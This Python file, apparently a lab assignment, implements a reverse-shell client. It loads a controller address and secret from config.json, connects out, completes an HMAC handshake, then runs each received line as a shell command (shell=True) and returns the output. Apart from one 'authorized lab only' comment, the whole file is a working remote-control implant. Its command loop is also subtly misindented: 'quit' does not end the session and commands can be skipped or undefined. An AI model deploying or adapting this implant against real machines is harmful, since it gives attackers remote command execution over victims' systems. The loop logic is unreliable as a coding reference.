import json
import os
import socket
import subprocess

# req 4 imports
import hashlib
import hmac
import secrets

# req 4 function for signing the challenge with the secret key
def sign_challenge(secret: str, challenge: str) -> str:
    return hmac.new(
        secret.encode("utf-8"),
        challenge.encode("utf-8"),
        hashlib.sha256,
    ).hexdigest()

# Find and load config.json from the same directory as this script.
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CONFIG_PATH = os.path.join(BASE_DIR, "config.json")

with open(CONFIG_PATH, "r", encoding="utf-8") as f:
    config = json.load(f)

# Read the controller's address and port from the json config file.
HOST = config["host"]
PORT = int(config["port"])
SECRET = config["secret"] # req 4

# Connect to the controller and process its newline-delimited messages. Since
# TCP is a byte stream, buffer data until a complete command line arrives.
with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
    sock.connect((HOST, PORT))

    # req 4 HMAC challenge-response handshake before allowing commands
    auth_buf = ""
    while "\n" not in auth_buf:
        chunk = sock.recv(4096).decode("utf-8", errors="replace")
        if not chunk:
            break
        auth_buf += chunk

    auth_ok = False
    buffer = ""

    if "\n" in auth_buf:
        challenge_line, remainder = auth_buf.split("\n", 1)
        challenge_line = challenge_line.strip()
        if challenge_line.startswith("AUTH_CHALLENGE "):
            nonce = challenge_line.split(" ", 1)[1].strip()
            digest = sign_challenge(SECRET, nonce)
            sock.sendall(f"AUTH_RESP {digest}\n".encode("utf-8"))

            status_buf = remainder
            while "\n" not in status_buf:
                chunk = sock.recv(4096).decode("utf-8", errors="replace")
                if not chunk:
                    break
                status_buf += chunk

            if "\n" in status_buf:
                status_line, buffer = status_buf.split("\n", 1)
                if status_line.strip() == "AUTH_OK":
                    auth_ok = True
                else:
                    print("[-] Controller rejected authentication")

    if auth_ok:
        while True:
            chunk = sock.recv(4096).decode("utf-8", errors="replace")
            if not chunk:
                break
            buffer += chunk
            while "\n" in buffer:
                line, buffer = buffer.split("\n", 1)
                cmd = line.strip()
                if cmd == "quit":
                    break
                if not cmd:
                    continue

            # Run the received command locally and return its output. WARNING:
            # shell=True allows arbitrary shell commands; use only in an
            # authorized, isolated lab.
            try:
                proc = subprocess.run(
                    cmd,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=10,
                )
                out = proc.stdout + proc.stderr
                if not out:
                    out = f"(no output, exit code {proc.returncode})\n"
                elif not out.endswith("\n"):
                    out += "\n"
            except Exception as exc:
                out = f"[error] {exc}\n"

            # Send the command output or error back over the TCP connection.
            sock.sendall(out.encode("utf-8"))
